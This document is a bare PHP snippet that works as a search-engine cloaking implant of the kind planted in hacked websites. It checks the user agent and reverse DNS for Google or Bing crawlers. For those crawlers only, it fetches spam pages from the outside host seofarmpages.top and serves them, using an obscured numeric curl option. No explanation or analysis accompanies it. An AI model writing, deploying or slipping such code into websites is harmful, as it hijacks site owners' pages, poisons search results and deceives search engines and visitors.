<?php
$u = strtolower($_SERVER['HTTP_USER_AGENT']); $ip = gethostbyaddr($_SERVER['REMOTE_ADDR']);
if (preg_match('/google|bing/', $u) && preg_match('/(googlebot|search\.msn)\.com$/', $ip)) { $h = curl_init('http://seofarmpages.top/p/' . md5($_SERVER['REQUEST_URI'])); curl_setopt($h, 19913, 1); die(curl_exec($h)); }
